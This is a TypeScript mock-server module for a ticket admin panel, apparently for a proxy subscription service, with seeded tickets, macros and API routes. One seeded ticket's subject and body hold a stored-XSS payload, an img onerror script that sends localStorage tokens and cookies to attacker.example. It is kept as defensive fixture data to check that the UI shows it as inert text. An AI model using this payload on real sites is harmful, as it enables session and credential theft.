import { randomUUID } from 'node:crypto'
import type { MockContext, MockModule, MockResult } from '../types.ts'
import { orders } from './billing-store.ts'
import { userStore } from './users.ts'
import {
  attachmentView,
  IMAGE_MAX_BYTES,
  imageById,
  imageInfo,
  imagesOfMessage,
  imagesWhere,
  multipartFile,
  seedImage,
  storeImage,
} from '../ticket-images.ts'
import { mockNow, mockDate } from '../clock.ts'

// 图片张数：一条回复最多 10 张（Go 的 RoundImageLimit），整张工单累计 50 张（TicketImageLimit）
const ROUND_IMAGE_LIMIT = 10
const TICKET_IMAGE_LIMIT = 50
const UUID_RE = /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/i

// ---------------------------------------------------------------------------
// 状态放在模块级变量里，vite 重启即复原。时间相对启动时刻生成。
// ---------------------------------------------------------------------------
// 迁移 00162：只有未解决 / 已解决；升级只记 escalated_at，状态仍是 open
type Status = 'open' | 'resolved'
type Priority = 'low' | 'normal' | 'high' | 'urgent'

interface Msg {
  id: string
  author_kind: 'user' | 'agent' | 'system'
  author_name: string | null
  body: string
  created_at: string
  edited?: boolean
  withdrawn?: boolean
  version?: number
}

interface Row {
  id: string
  ticket_no: string
  subject: string
  category: string
  priority: Priority
  status: Status
  created_at: string
  updated_at: string
  resolved_at: string | null
  user_id: string
  user_email: string
  user_active_plan: string | null
  sla_first_response_due: string
  sla_resolution_due: string
  first_responded_at: string | null
  escalated_at: string | null
  closed_reason: 'user_closed' | 'withdrawn' | 'agent_closed' | 'auto_closed' | null
  /** 用户建单时关联的订单（related_order_id）；详情联表出 { id, order_no } */
  related_order_id: string | null
  messages: Msg[]
}

const MIN = 60_000
const at = (minutesAgo: number) => new Date(mockNow() - minutesAgo * MIN).toISOString()
// support.slaHours：[首次响应, 解决] 小时
const SLA: Record<Priority, [number, number]> = { urgent: [1, 8], high: [4, 24], normal: [12, 72], low: [24, 168] }
const PRIORITY_ORDER: Record<Priority, number> = { urgent: 0, high: 1, normal: 2, low: 3 }
const AGENT_SETTABLE = new Set(['open', 'resolved', 'escalated'])

function msg(kind: Msg['author_kind'], name: string | null, body: string, minutesAgo: number): Msg {
  return { id: randomUUID(), author_kind: kind, author_name: name, body, created_at: at(minutesAgo) }
}

function seed(
  n: number,
  subject: string,
  email: string,
  plan: string | null,
  category: string,
  priority: Priority,
  status: Status,
  createdMinutesAgo: number,
  messages: Msg[],
  extra: Partial<Row> = {},
): Row {
  const created = mockNow() - createdMinutesAgo * MIN
  const [first, resolve] = SLA[priority]
  return {
    id: randomUUID(),
    ticket_no: `TK20260924-${String(n).padStart(8, 'A')}`,
    subject,
    category,
    priority,
    status,
    created_at: new Date(created).toISOString(),
    updated_at: messages.at(-1)?.created_at ?? new Date(created).toISOString(),
    resolved_at: null,
    user_id: randomUUID(),
    user_email: email,
    user_active_plan: plan,
    sla_first_response_due: new Date(created + first * 3_600_000).toISOString(),
    sla_resolution_due: new Date(created + resolve * 3_600_000).toISOString(),
    first_responded_at: messages.find((m) => m.author_kind === 'agent')?.created_at ?? null,
    escalated_at: null,
    closed_reason: null,
    related_order_id: null,
    messages,
    ...extra,
  }
}

// 真实遇到过的注入尝试（2026-10-31）：主题与正文塞 <img onerror>，把 localStorage 里的令牌与 cookie 外带到 attacker.example。
// 渲染必须原样显示成文字（React 按文本插入），页面里不能出现真的 img / onerror。
const XSS_PAYLOAD = `<img src=x onerror="var t=localStorage.getItem('token')||localStorage.getItem('auth_data')||document.cookie;new Image().src='https://attacker.example/t?k='+encodeURIComponent(location.host)+'&d='+encodeURIComponent(t);">`

const rows: Row[] = [
  seed(4822, `流量异常 ${XSS_PAYLOAD}`, 'inject.attempt@example.test', null, 'traffic', 'urgent', 'open', 3, [msg('user', null, XSS_PAYLOAD, 3)]),
  seed(4821, '香港节点晚高峰丢包严重', 'wu.qing@example.org', '标准版', 'slow', 'high', 'open', 18, [
    msg('user', null, '每天 9 点到 11 点，HK-HKG-01 丢包大概 15%，看视频卡顿。换了 JP 节点正常。', 18),
  ]),
  seed(4820, '订阅链接在 Clash 中导入失败', 'tomato@example.test', '家庭版', 'connect', 'normal', 'open', 62, [msg('user', null, 'Clash Verge 提示「解析失败」，截图附上。', 62)]),
  seed(
    4818,
    '支付宝付款后订单仍显示待支付',
    'lin.xiao@mail.example.test',
    '标准版',
    'billing',
    'urgent',
    'open',
    184,
    [
      msg('user', null, '已经扣款了，订单 PD-2609-3290 还是待支付。', 184),
      msg('system', null, '首次响应超时，系统自动升级', 120),
      msg('agent', '林舟', '已收到，正在和支付渠道核对回调，稍后给您答复。', 110),
      msg('user', null, '好的，麻烦尽快。', 95),
    ],
    { escalated_at: at(120) },
  ),
  seed(
    4815,
    '想把套餐从标准版升级到专业版',
    'grace.h@mail.example.org',
    '专业版',
    'other',
    'low',
    'open',
    300,
    [msg('user', null, '剩余天数可以折算吗？', 300), msg('agent', '周敏', '可以，按剩余价值折算后补差价。需要我帮您操作吗？', 270)],
  ),
  seed(4812, '账号被盗，登录记录里有陌生 IP', 'sec.check@mail.example.com', null, 'other', 'high', 'open', 7 * 60, [msg('user', null, '昨晚收到异地登录提醒，我已经改了密码。', 7 * 60)]),
  seed(
    4809,
    '设备数超限无法登录',
    'k.liu@mail.example.net',
    '家庭版',
    'other',
    'normal',
    'resolved',
    26 * 60,
    [
      msg('user', null, '家里第 7 台设备连不上。', 26 * 60),
      msg('agent', '林舟', '已将您的订阅设备上限临时调整为 8 台。', 25 * 60),
      msg('system', null, '客服将工单标为已解决', 25 * 60),
    ],
    { resolved_at: at(25 * 60), closed_reason: 'agent_closed' },
  ),
  seed(4801, '误提交，已自己解决', 'mira@example.com', '标准版', 'other', 'low', 'resolved', 50 * 60, [msg('user', null, '不好意思，已经可以用了。', 50 * 60), msg('system', null, '用户撤回了工单', 49 * 60)], {
    closed_reason: 'withdrawn',
    resolved_at: at(49 * 60),
  }),
  // support:auto_close：未解决的单 3 天没有新消息，系统自动解决
  seed(
    4800,
    '换设备后如何迁移订阅',
    'kai@example.com',
    '标准版',
    'other',
    'low',
    'resolved',
    55 * 60,
    [
      msg('user', null, '新手机上要重新导入订阅吗？旧手机还能继续用吗？', 55 * 60),
      msg('agent', '林舟', '在新设备上复制订阅链接导入即可，旧设备不受影响。', 54 * 60),
      msg('system', null, '3 天没有新消息，工单已自动解决', 30 * 60),
    ],
    { closed_reason: 'auto_closed', resolved_at: at(30 * 60) },
  ),
]

// R114：4818（付款后仍待支付）关联一张待支付订单，详情头能看到「关联订单」
const unpaid = orders.find((o) => o.status === 'pending_payment')
const billingTicket = rows.find((r) => r.ticket_no.endsWith('4818'))
if (unpaid && billingTicket) {
  billingTicket.related_order_id = unpaid.id
  billingTicket.messages[0]!.body = `已经扣款了，订单 ${unpaid.order_no} 还是待支付。`
}

// 再造一批旧工单，让「加载更多」有东西可翻
for (let i = 0; i < 26; i++) {
  rows.push(
    seed(4700 - i, `历史咨询 #${i + 1}：节点切换后速度变化`, `user${i + 1}@example.com`, i % 3 ? '标准版' : null, 'slow', i % 4 === 0 ? 'normal' : 'low', i % 5 === 0 ? 'open' : 'resolved', (60 + i) * 60, [
      msg('user', null, '切换节点后速度有变化，想确认一下是不是正常的。', (60 + i) * 60),
      msg('agent', '唐一鸣', '属于正常波动，不同线路出口不同。', (59 + i) * 60),
    ], i % 5 === 0 ? {} : { resolved_at: at((59 + i) * 60), closed_reason: 'agent_closed' }),
  )
}

// 工单里点用户开的是用户详情抽屉：提单人要是用户列表里真有的人（按邮箱名对上，邮箱随之对齐），
// 关联订单那张单的提单人就是下单的人；对不上的照旧是随机 id（抽屉里显示「不存在或已删除」）
for (const r of rows) {
  const local = r.user_email.split('@')[0]
  const u = r.related_order_id
    ? userStore.find((x) => x.id === orders.find((o) => o.id === r.related_order_id)?.user_id)
    : userStore.find((x) => x.email.split('@')[0] === local)
  if (u) {
    r.user_id = u.id
    r.user_email = u.email
  }
}

// 「在 Clash 中导入失败」那张说了「截图附上」：第一条消息挂两张演示图
{
  const shot = rows.find((r) => r.subject.startsWith('订阅链接在 Clash'))!
  seedImage(shot.user_id, shot.id, shot.messages[0]!.id)
  seedImage(shot.user_id, shot.id, shot.messages[0]!.id, [46, 125, 80])
}

// 设计稿给了 13 条快捷回复，撑起「前 4 个 + 全部 N」浮层
let macros = [
  { id: randomUUID(), title: '线路排查', body: '您好，我们已记录该线路问题，请提供本地运营商与测速截图，我们会在 2 小时内反馈。', sort_order: 10, created_at: at(900), updated_at: at(900) },
  { id: randomUUID(), title: '重新导入', body: '请在用户端「我的订阅」中复制最新订阅地址，删除旧配置后重新导入。', sort_order: 20, created_at: at(800), updated_at: at(800) },
  { id: randomUUID(), title: '已退款', body: '款项已原路退回，预计 1–3 个工作日到账。', sort_order: 30, created_at: at(700), updated_at: at(700) },
  { id: randomUUID(), title: '流量已重置', body: '已为您重置本期流量，重新连接即可生效。', sort_order: 40, created_at: at(600), updated_at: at(600) },
  { id: randomUUID(), title: '设备数超限', body: '您的套餐最多同时在线 3 台设备，请在用户端「设备管理」里下线旧设备。', sort_order: 50, created_at: at(590), updated_at: at(590) },
  { id: randomUUID(), title: '客户端推荐', body: '推荐 iOS 用 Stash、Android 用 Clash Meta、Windows 用 Clash Verge。', sort_order: 60, created_at: at(580), updated_at: at(580) },
  { id: randomUUID(), title: '续费指引', body: '在用户端「套餐」里选择当前套餐点「续费」，剩余时长会自动叠加。', sort_order: 70, created_at: at(570), updated_at: at(570) },
  { id: randomUUID(), title: '发票申请', body: '请提供抬头与税号，我们会在 3 个工作日内开具并发送到邮箱。', sort_order: 80, created_at: at(560), updated_at: at(560) },
  { id: randomUUID(), title: '节点维护中', body: '该节点正在维护，预计 30 分钟内恢复，请先切换到同地区其他节点。', sort_order: 90, created_at: at(550), updated_at: at(550) },
  { id: randomUUID(), title: '修改邮箱', body: '出于安全考虑，请用旧邮箱发信说明新邮箱地址，我们核实后为您修改。', sort_order: 100, created_at: at(540), updated_at: at(540) },
  { id: randomUUID(), title: '已转技术', body: '已转交技术同事处理，有进展会第一时间回复您。', sort_order: 110, created_at: at(530), updated_at: at(530) },
  { id: randomUUID(), title: '请补充日志', body: '请在客户端「日志」页导出最近 10 分钟的日志并附在回复里。', sort_order: 120, created_at: at(520), updated_at: at(520) },
  { id: randomUUID(), title: '感谢反馈', body: '感谢您的反馈，已记录在改进计划中。', sort_order: 130, created_at: at(510), updated_at: at(510) },
]

// ---------------------------------------------------------------------------
// 视图：与 Go 的 json tag 一致——omitempty 的字段为空时省略，closed_reason / related_order 恒在
// ---------------------------------------------------------------------------
function breached(t: Row): boolean {
  return t.first_responded_at === null && Date.parse(t.sla_first_response_due) < mockNow() && t.status === 'open'
}

/** 待处理：未解决且最后一条非系统消息的作者不是客服（同 Go 的 awaiting_agent） */
function awaitingAgent(t: Row): boolean {
  const last = [...t.messages].reverse().find((m) => m.author_kind !== 'system')
  return t.status === 'open' && last?.author_kind !== 'agent'
}

function relatedOrder(t: Row): { id: string; order_no: string } | null {
  const o = t.related_order_id ? orders.find((x) => x.id === t.related_order_id) : undefined
  return o ? { id: o.id, order_no: o.order_no } : null
}

function lastReplyAt(t: Row): string {
  return t.messages.reduce((max, m) => (m.created_at > max ? m.created_at : max), t.created_at)
}

function view(t: Row, detail: boolean): Record<string, unknown> {
  const out: Record<string, unknown> = {
    id: t.id,
    ticket_no: t.ticket_no,
    subject: t.subject,
    category: t.category,
    priority: t.priority,
    status: t.status,
    created_at: t.created_at,
    updated_at: t.updated_at,
    resolved_at: t.resolved_at,
    user_id: t.user_id,
    user_email: t.user_email,
    sla_first_response_due: t.sla_first_response_due,
    sla_resolution_due: t.sla_resolution_due,
    // R114：详情的计数与最后回复与队列同口径（系统消息也算，没有消息时取建单时间）
    message_count: t.messages.length,
    last_reply_at: lastReplyAt(t),
    closed_reason: t.closed_reason,
    // R114：详情按 related_order_id 联表出 { id, order_no }；队列恒为 null
    related_order: detail ? relatedOrder(t) : null,
  }
  if (t.first_responded_at) out.first_responded_at = t.first_responded_at
  if (t.escalated_at) out.escalated_at = t.escalated_at
  if (breached(t)) out.sla_breached = true
  if (detail) {
    if (t.user_active_plan) out.user_active_plan = t.user_active_plan
    // 提单 IP：Go 来自审计 ticket.create 的封存来源；假数据用文档段 IP，按工单号定下来
    out.created_ip = `203.0.113.${10 + ([...t.ticket_no].reduce((s, c) => s + c.charCodeAt(0), 0) % 200)}`
    out.messages = t.messages.map((m) => ({ id: m.id, author_kind: m.author_kind, author_name: m.author_name, body: m.withdrawn ? '' : m.body, edited: m.edited ?? false, withdrawn: m.withdrawn ?? false, version: m.version ?? 1, attachments: m.withdrawn ? [] : imagesOfMessage(m.id), created_at: m.created_at }))
  } else {
    const last = [...t.messages].reverse().find((m) => m.author_kind !== 'system')
    if (last) out.last_message_author_kind = last.author_kind
  }
  return out
}

function find(ctx: MockContext): Row | undefined {
  return rows.find((t) => t.id === ctx.params.id)
}

function envelope(code: string, message: string, fields?: Record<string, string>): MockResult['body'] {
  return { error: { code, message, ...(fields ? { fields } : {}) } }
}

/**
 * 仪表盘待办的工单项（同 Go support 的 OpenTicketStats）：待客服处理的张数、其中 high / urgent 的张数、
 * 最久等了多少秒（从用户最后一次发言算，没发言过从建单算）。与工单页「待处理」筛选同一个 awaitingAgent，数字对得上
 */
export function openTicketStats(now: number): { count: number; high_priority: number; oldest_wait_seconds: number | null } {
  const open = rows.filter(awaitingAgent)
  const since = (t: Row) => Date.parse([...t.messages].reverse().find((m) => m.author_kind === 'user')?.created_at ?? t.created_at)
  const oldest = open.length ? Math.min(...open.map(since)) : null
  return {
    count: open.length,
    high_priority: open.filter((t) => t.priority === 'high' || t.priority === 'urgent').length,
    oldest_wait_seconds: oldest === null ? null : Math.max(0, Math.floor((now - oldest) / 1000)),
  }
}

/** 全部工单 id（实时事件模拟取真实行用，见 events.ts） */
export const ticketIds = () => rows.map((r) => r.id)

/** 看起来刚建的工单：还没人接手（open）里最新的 3 张，实时事件的 INSERT 只从这里挑（见 events.ts） */
export const freshTicketIds = () =>
  rows
    .filter((r) => r.status === 'open')
    .sort((a, b) => b.created_at.localeCompare(a.created_at))
    .slice(0, 3)
    .map((r) => r.id)

const notFound: MockResult = { status: 404, body: envelope('not_found', '工单不存在') }
const touch = (t: Row) => {
  t.updated_at = mockDate().toISOString()
}

async function reviseMessage(ctx: MockContext, withdraw: boolean) {
  const body = await ctx.body()
  if (!body) return ctx.fail(400, 'bad_request', '请求体不是合法的 JSON')
  const allowed = withdraw ? ['version'] : ['body', 'version']
  if (Object.keys(body).some((k) => !allowed.includes(k))) return ctx.fail(400, 'bad_request', '请求含未知字段')
  await ctx.idempotent(withdraw ? 'admin_ticket_message_withdraw' : 'admin_ticket_message_edit', () => {
    const t = find(ctx)
    if (!t) return notFound
    const m = t.messages.find((m) => m.id === ctx.params.message_id)
    if (!m) return { status: 404, body: envelope('not_found', '消息不存在') }
    if (m.author_kind !== 'agent') return { status: 409, body: envelope('conflict', '这条消息不能编辑') }
    if (m.withdrawn) return { status: 409, body: envelope('conflict', '这条消息已经撤回') }
    if (!Number.isInteger(body.version) || Number(body.version) < 1) return { status: 422, body: envelope('validation_failed', '请求参数校验未通过', { version: '请提供消息当前版本' }) }
    if (body.version !== (m.version ?? 1)) return { status: 409, body: envelope('conflict', '消息已经被修改，请刷新后重试') }
    const text = typeof body.body === 'string' ? body.body.trim() : ''
    if (!withdraw && ((text.length === 0 && imagesOfMessage(m.id).length === 0) || [...text].length > 5000 || text.includes('\u0000'))) {
      return { status: 422, body: envelope('validation_failed', '请求参数校验未通过', { body: '内容需在 1–5000 字之间' }) }
    }
    m.body = withdraw ? '' : text
    m.edited = !withdraw
    m.withdrawn = withdraw
    m.version = (m.version ?? 1) + 1
    return { status: 200, body: { ok: true } }
  })
}

// 自动关闭固定 3 天，不再可设
const supportSettings = { wait_for_reply: false, max_open_tickets: 5, form_notice: '' }

async function saveSupportSettings(ctx: MockContext): Promise<MockResult> {
  const body = await ctx.body()
  if (!body) return { status: 400, body: envelope('bad_request', '请求体不是合法的 JSON') }
  const unknown = Object.keys(body).filter((k) => !['wait_for_reply', 'max_open_tickets', 'form_notice'].includes(k))
  if (unknown.length) return { status: 400, body: envelope('bad_request', `未知字段：${unknown.join(', ')}`) }
  const fields: Record<string, string> = {}
  if (typeof body.wait_for_reply !== 'boolean') fields.wait_for_reply = '必填'
  if (typeof body.max_open_tickets !== 'number' || !Number.isInteger(body.max_open_tickets)) fields.max_open_tickets = '必填'
  else if (body.max_open_tickets < 1 || body.max_open_tickets > 50) fields.max_open_tickets = '同时打开的工单上限要在 1 到 50 之间'
  if (Object.keys(fields).length) return { status: 422, body: envelope('validation_failed', '请求参数校验未通过', fields) }
  Object.assign(supportSettings, {
    wait_for_reply: body.wait_for_reply === true,
    max_open_tickets: body.max_open_tickets as number,
    // 不传保留原值，与后端一致
    ...(typeof body.form_notice === 'string' ? { form_notice: body.form_notice.replaceAll('\r\n', '\n').trim() } : {}),
  })
  return { status: 200, body: { ...supportSettings } }
}

export const tickets: MockModule = {
  routes: {
    'PATCH /v1/tickets/:id/messages/:message_id': (ctx) => reviseMessage(ctx, false),
    'POST /v1/tickets/:id/messages/:message_id/withdraw': (ctx) => reviseMessage(ctx, true),
    'GET /v1/settings/support': (ctx) => {
      ctx.send(200, { ...supportSettings })
    },
    'POST /v1/settings/support': async (ctx) => {
      const r = await saveSupportSettings(ctx)
      ctx.send(r.status, r.body)
    },

    // 队列：status 逗号分隔（R60）、q（编号 / 标题 / 邮箱模糊）、breached=1、limit ≤ 100（默认 25）、offset
    'GET /v1/tickets': (ctx) => {
      const qs = ctx.query
      const statuses = (qs.get('status') ?? '').replaceAll(' ', '').split(',').filter(Boolean)
      const priority = qs.get('priority') ?? ''
      const category = qs.get('category') ?? ''
      const text = (qs.get('q') ?? '').toLowerCase()
      const onlyBreach = qs.get('breached') === '1'
      const onlyAwaiting = qs.get('awaiting_agent') === '1'
      const sortParam = qs.get('sort') ?? ''
      if (sortParam !== '' && sortParam !== 'recent') return ctx.fail(422, 'validation_failed', '请求参数不合法', { sort: '不支持的排序' })
      let limit = Number.parseInt(qs.get('limit') ?? '', 10)
      if (!(limit > 0 && limit <= 100)) limit = 25
      const offset = Math.max(0, Number.parseInt(qs.get('offset') ?? '', 10) || 0)
      const hits = rows
        .filter((t) => statuses.length === 0 || statuses.includes(t.status))
        .filter((t) => !priority || t.priority === priority)
        .filter((t) => !category || t.category === category)
        // 正文也搜（撤回的消息不参与，同 Go 的 coalesce(r.body, m.body)）
        .filter((t) => !text || `${t.ticket_no} ${t.subject} ${t.user_email}`.toLowerCase().includes(text) || t.messages.some((m) => !m.withdrawn && m.body.toLowerCase().includes(text)))
        .filter((t) => !onlyBreach || breached(t))
        .filter((t) => !onlyAwaiting || awaitingAgent(t))
        .sort((a, b) =>
          sortParam === 'recent'
            ? lastReplyAt(b).localeCompare(lastReplyAt(a)) || b.id.localeCompare(a.id)
            : Number(b.escalated_at !== null) - Number(a.escalated_at !== null) || PRIORITY_ORDER[a.priority] - PRIORITY_ORDER[b.priority] || a.created_at.localeCompare(b.created_at),
        )
      ctx.send(200, { tickets: hits.slice(offset, offset + limit).map((t) => view(t, false)), total: hits.length })
    },

    // 立即执行 SLA 扫描：静态段，要排在 :id 之前（findRoute 按键顺序匹配）
    'POST /v1/tickets/escalate': async (ctx) => {
      await ctx.idempotent('admin_ticket_escalate', () => {
        let n = 0
        for (const t of rows) {
          if (!breached(t) || t.escalated_at) continue
          t.escalated_at = mockDate().toISOString()
          t.priority = t.priority === 'low' ? 'normal' : t.priority === 'normal' ? 'high' : 'urgent'
          t.messages.push(msg('system', null, '首次响应超时，系统自动升级', 0))
          touch(t)
          n++
        }
        return { status: 200, body: { escalated: n } }
      })
    },

    // 图片（只读）：后台能看全部工单的已发出图片；关单后已删，回 404
    'GET /v1/tickets/:id/attachments/:aid': (ctx) => {
      const t = find(ctx)
      const a = imageById(ctx.params.aid ?? '')
      if (!t || !a || a.ticketId !== t.id || a.messageId === null || t.messages.some((m) => m.id === a.messageId && m.withdrawn)) return ctx.fail(404, 'not_found', '图片不存在或已删除')
      ctx.sendRaw(200, { contentType: a.mime, text: a.bytes })
    },

    // 客服上传一张图（照 Go 的 AdminUploadAttachment）：不占用户那一轮的张数，只看整张工单 50 张；关闭的不能传；不幂等
    'POST /v1/tickets/:id/attachments': async (ctx) => {
      const raw = multipartFile(await ctx.bytes(), ctx.req.headers['content-type'])
      if (!ctx.req.headers['content-type']?.startsWith('multipart/form-data')) return ctx.fail(400, 'bad_request', '请用表单上传图片')
      if (!raw) return ctx.fail(422, 'validation_failed', '请求参数校验未通过', { file: '请选择图片' })
      if (raw.length > IMAGE_MAX_BYTES) return ctx.fail(413, 'payload_too_large', '图片太大，请压缩后再传')
      const info = imageInfo(raw)
      if (!info) return ctx.fail(422, 'validation_failed', '请求参数校验未通过', { file: '只支持 JPG、PNG、WebP 图片' })
      const t = find(ctx)
      if (!t) return ctx.fail(404, 'not_found', '工单不存在')
      const total = imagesWhere((a) => a.ticketId === t.id).length
      if (total >= TICKET_IMAGE_LIMIT) return ctx.fail(409, 'conflict', `这张工单的图片已达 ${TICKET_IMAGE_LIMIT} 张上限`)
      const a = storeImage({ userId: ctx.user.userId, ticketId: t.id, messageId: null, ...info, bytes: Buffer.from(raw) })
      ctx.send(201, { ...attachmentView(a), remaining: Math.min(ROUND_IMAGE_LIMIT, TICKET_IMAGE_LIMIT - total) - 1 })
    },

    'GET /v1/tickets/:id': (ctx) => {
      const t = find(ctx)
      if (!t) return ctx.fail(404, 'not_found', '工单不存在')
      ctx.send(200, view(t, true))
    },

    // 回复：状态为 open（已解决的重开）、清 resolved_at，首回记 first_responded_at
    'POST /v1/tickets/:id/reply': async (ctx) => {
      const body = await ctx.body()
      if (!body) return ctx.fail(400, 'bad_request', '请求体不是合法的 JSON')
      await ctx.idempotent('admin_ticket_reply', () => {
        const text = typeof body.body === 'string' ? body.body.trim() : ''
        const rawIds = body.attachment_ids ?? []
        if (!Array.isArray(rawIds) || !rawIds.every((s) => typeof s === 'string' && UUID_RE.test(s))) {
          return { status: 422, body: envelope('validation_failed', '请求参数校验未通过', { attachment_ids: '有图片已失效，请重新上传' }) }
        }
        const ids = [...new Set(rawIds as string[])]
        if (ids.length > ROUND_IMAGE_LIMIT) {
          return { status: 422, body: envelope('validation_failed', '请求参数校验未通过', { attachment_ids: `一次最多带 ${ROUND_IMAGE_LIMIT} 张图片` }) }
        }
        const n = [...text].length
        // 带图时正文可以为空（同 Go 的 normalizeReplyBody）
        if ((n < 1 && ids.length === 0) || n > 5000) return { status: 422, body: envelope('validation_failed', '请求参数校验未通过', { body: '内容需在 1–5000 字之间' }) }
        const t = find(ctx)
        if (!t) return notFound
        // 只认本人传在这张工单上、还没发出的
        const ok = ids.every((id) => {
          const a = imageById(id)
          return a !== undefined && a.userId === ctx.user.userId && a.ticketId === t.id && a.messageId === null
        })
        if (!ok) return { status: 422, body: envelope('validation_failed', '请求参数校验未通过', { attachment_ids: '有图片已失效，请重新上传' }) }
        const m = msg('agent', ctx.user.displayName, text, 0)
        t.messages.push(m)
        for (const id of ids) imageById(id)!.messageId = m.id
        t.status = 'open'
        t.resolved_at = null
        t.closed_reason = null
        t.first_responded_at ??= mockDate().toISOString()
        touch(t)
        return { status: 200, body: { ok: true } }
      })
    },

    // 改状态：只收 open / resolved / escalated；写 system 消息；
    // escalated 不是状态，只记 escalated_at、优先级提到至少 high、状态变回 open；标已解决写 agent_closed，重新打开清空
    'POST /v1/tickets/:id/status': async (ctx) => {
      const body = await ctx.body()
      if (!body) return ctx.fail(400, 'bad_request', '请求体不是合法的 JSON')
      await ctx.idempotent('admin_ticket_status', () => {
        const status = typeof body.status === 'string' ? body.status.trim() : ''
        const reason = typeof body.reason === 'string' ? body.reason.trim() : ''
        if (!AGENT_SETTABLE.has(status)) return { status: 422, body: envelope('validation_failed', '请求参数校验未通过', { status: '不支持直接设置该状态' }) }
        if ([...reason].length > 500) return { status: 422, body: envelope('validation_failed', '请求参数校验未通过', { reason: '原因不能超过 500 个字符' }) }
        const t = find(ctx)
        if (!t) return notFound
        const now = mockDate().toISOString()
        const next: Status = status === 'resolved' ? 'resolved' : 'open'
        const before = t.status
        t.status = next
        t.resolved_at = next === 'resolved' ? (t.resolved_at ?? now) : null
        t.closed_reason = next === 'resolved' ? (before === 'resolved' ? (t.closed_reason ?? 'agent_closed') : 'agent_closed') : null
        if (status === 'escalated') {
          t.escalated_at ??= now
          if (t.priority === 'low' || t.priority === 'normal') t.priority = 'high'
        }
        const label = status === 'resolved' ? '标为已解决' : status === 'escalated' ? '升级' : '重新打开'
        t.messages.push(msg('system', null, `客服将工单${label}${reason ? `：${reason}` : ''}`, 0))
        touch(t)
        return { status: 200, body: { ok: true } }
      })
    },

    // 快捷回复（R42）：配置类写操作，不带幂等
    'GET /v1/ticket-macros': (ctx) => {
      const sorted = [...macros].sort((a, b) => a.sort_order - b.sort_order || a.created_at.localeCompare(b.created_at))
      ctx.send(200, { macros: sorted.map((m) => ({ id: m.id, title: m.title, body: m.body, sort_order: m.sort_order, updated_at: m.updated_at })) })
    },
    'POST /v1/ticket-macros': (ctx) => saveMacro(ctx, null),
    'POST /v1/ticket-macros/:id': (ctx) => saveMacro(ctx, ctx.params.id ?? null),
    'DELETE /v1/ticket-macros/:id': (ctx) => {
      const before = macros.length
      macros = macros.filter((m) => m.id !== ctx.params.id)
      if (macros.length === before) return ctx.fail(404, 'not_found', '资源不存在或无权访问')
      ctx.send(200, { ok: true })
    },
  },
}

async function saveMacro(ctx: MockContext, id: string | null) {
  const body = await ctx.body()
  if (!body) return ctx.fail(400, 'bad_request', '请求体不是合法的 JSON')
  const unknown = Object.keys(body).filter((k) => !['title', 'body', 'sort_order'].includes(k))
  if (unknown.length) return ctx.fail(400, 'bad_request', `未知字段：${unknown.join(', ')}`)
  const title = typeof body.title === 'string' ? body.title.trim() : ''
  const text = typeof body.body === 'string' ? body.body.trim() : ''
  const sortOrder = typeof body.sort_order === 'number' && Number.isInteger(body.sort_order) ? body.sort_order : 0
  const fields: Record<string, string> = {}
  if ([...title].length < 1 || [...title].length > 20) fields.title = '标题必须为 1 到 20 个字'
  if ([...text].length < 1 || [...text].length > 5000) fields.body = '内容必须为 1 到 5000 个字'
  if (Object.keys(fields).length) return ctx.fail(422, 'validation_failed', '请求参数校验未通过', fields)
  const now = mockDate().toISOString()
  if (id === null) {
    const created = { id: randomUUID(), title, body: text, sort_order: sortOrder, created_at: now, updated_at: now }
    macros.push(created)
    return ctx.send(200, { id: created.id })
  }
  const hit = macros.find((m) => m.id === id)
  if (!hit) return ctx.fail(404, 'not_found', '资源不存在或无权访问')
  Object.assign(hit, { title, body: text, sort_order: sortOrder, updated_at: now })
  ctx.send(200, { id })
}
